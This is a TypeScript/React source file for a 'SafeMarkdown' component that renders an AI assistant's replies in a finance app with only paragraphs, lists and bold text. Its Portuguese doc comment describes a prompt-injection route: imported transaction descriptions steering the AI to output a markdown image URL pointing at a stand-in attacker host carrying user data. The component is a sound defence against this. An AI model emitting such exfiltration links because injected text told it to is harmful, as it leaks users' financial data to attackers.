import type { ReactNode } from "react";
import { cn } from "@/lib/utils";

/**
 * Renderiza a resposta da IA com um subconjunto mínimo de markdown: parágrafos, listas e
 * **negrito**. DE PROPÓSITO nada além disso: sem HTML, sem imagens e sem links.
 *
 * Descrições de transações vêm de fora (extratos importados) e podem tentar induzir a IA a
 * escrever `![](https://atacante/?dados=...)`; se isso virasse <img>, o navegador enviaria
 * os dados ao atacante sozinho. Aqui tudo que não é lista ou negrito vira texto puro (o React
 * escapa), então a sintaxe de imagem ou link aparece como texto e nada é carregado.
 */
type Block =
  | { type: "p"; lines: string[] }
  | { type: "ul" | "ol"; items: string[] };

const BULLET = /^\s*[-*•]\s+(.*)$/;
const ORDERED = /^\s*\d+[.)]\s+(.*)$/;
const HEADING = /^\s*#{1,6}\s+(.*)$/;

function parseBlocks(content: string): Block[] {
  const blocks: Block[] = [];
  let current: Block | null = null;

  const flush = () => {
    if (current) blocks.push(current);
    current = null;
  };

  for (const line of content.split(/\r?\n/)) {
    if (line.trim() === "") {
      flush();
      continue;
    }

    const bullet = BULLET.exec(line);
    const ordered = bullet ? null : ORDERED.exec(line);
    const listType = bullet ? "ul" : ordered ? "ol" : null;

    if (listType) {
      if (!current || current.type !== listType) {
        flush();
        current = { type: listType, items: [] };
      }
      current.items.push((bullet ?? ordered)![1]);
      continue;
    }

    // Títulos viram só um parágrafo (o negrito vem do texto do próprio título).
    const text = HEADING.exec(line)?.[1] ?? line;
    if (!current || current.type !== "p") {
      flush();
      current = { type: "p", lines: [] };
    }
    current.lines.push(HEADING.test(line) ? `**${text.replace(/\*\*/g, "")}**` : text);
  }

  flush();
  return blocks;
}

function renderInline(text: string): ReactNode[] {
  return text.split(/(\*\*[^*]+\*\*)/g).map((part, index) =>
    /^\*\*[^*]+\*\*$/.test(part) ? <strong key={index}>{part.slice(2, -2)}</strong> : part,
  );
}

export function SafeMarkdown({ content, className }: { content: string; className?: string }) {
  return (
    <div className={cn("space-y-2 text-sm leading-relaxed", className)}>
      {parseBlocks(content).map((block, index) => {
        if (block.type === "p") {
          return (
            <p key={index}>
              {block.lines.map((line, lineIndex) => (
                <span key={lineIndex}>
                  {lineIndex > 0 && <br />}
                  {renderInline(line)}
                </span>
              ))}
            </p>
          );
        }

        const List = block.type === "ul" ? "ul" : "ol";
        return (
          <List key={index} className={cn("space-y-1 pl-5", block.type === "ul" ? "list-disc" : "list-decimal")}>
            {block.items.map((item, itemIndex) => (
              <li key={itemIndex}>{renderInline(item)}</li>
            ))}
          </List>
        );
      })}
    </div>
  );
}
